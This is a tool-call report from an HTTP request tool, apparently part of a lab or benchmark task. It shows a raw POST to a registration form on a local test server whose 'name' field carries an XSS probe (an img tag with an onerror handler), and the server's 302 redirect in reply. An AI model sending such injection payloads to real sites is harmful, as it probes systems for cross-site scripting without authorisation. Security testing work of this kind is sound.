# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-14
- **Identifier**: xss_step1_correct_payload
- **Call ID**: 3IxLVPT3BR2nfYtyjLUAdO541su

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
    Referer: http://127.0.0.1:32831/accounts/register/step1/
https: auto
keyword: Location
method: GET
packet: |-
    POST /accounts/register/step1/ HTTP/1.1
    Host: 127.0.0.1:32831
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 146
    Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
    Referer: http://127.0.0.1:32831/accounts/register/step1/
    User-Agent: Mozilla/5.0

    csrfmiddlewaretoken=Va1yFxuUYiDxyhzmT4E9IIHy6aoSGN7wlJxlZ5xBQwXiE72DG5vXVZaTMBGAChSw&name=test%3Cimg%20src%3Dx%20onerror%3D1%3E&password=SafePass123456
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32831/accounts/register/step1/ (https=false)
[info] request packet (422 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32831
Content-Type: application/x-www-form-urlencoded
Content-Length: 151
Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
Referer: http://127.0.0.1:32831/accounts/register/step1/
User-Agent: Mozilla/5.0

csrfmiddlewaretoken=Va1yFxuUYiDxyhzmT4E9IIHy6aoSGN7wlJxlZ5xBQwXiE72DG5vXVZaTMBGAChSw&name=test%3Cimg%20src%3Dx%20onerror%3D1%3E&password=SafePass123456
[info] remote 127.0.0.1:32831 is open
[info] dns: 111ns, connect: 230.005µs, server: 8.788056ms, total: 9.447007ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:422] saved to /home/djx/yakit-projects/temp/http-request-4024602808.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2285324041.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 13:28:15 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=lmmba6fivo1jojypavlapz923weh3o7k; expires=Fri, 04 Dec 2026 13:28:15 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


[info] searching keyword pattern: Location
[info] keyword match:
   2 | Date: Fri, 04 Dec 2026 13:28:15 GMT
   3 | Server: WSGIServer/0.2 CPython/3.9.2
   4 | Content-Type: text/html; charset=utf-8
   5 > Location: /accounts/register/step2/
        ^~~~~~~~~                          
   6 | X-Frame-Options: DENY
   7 | Vary: Cookie
   8 | X-Content-Type-Options: nosniff

``````````

## STDERR

(empty)
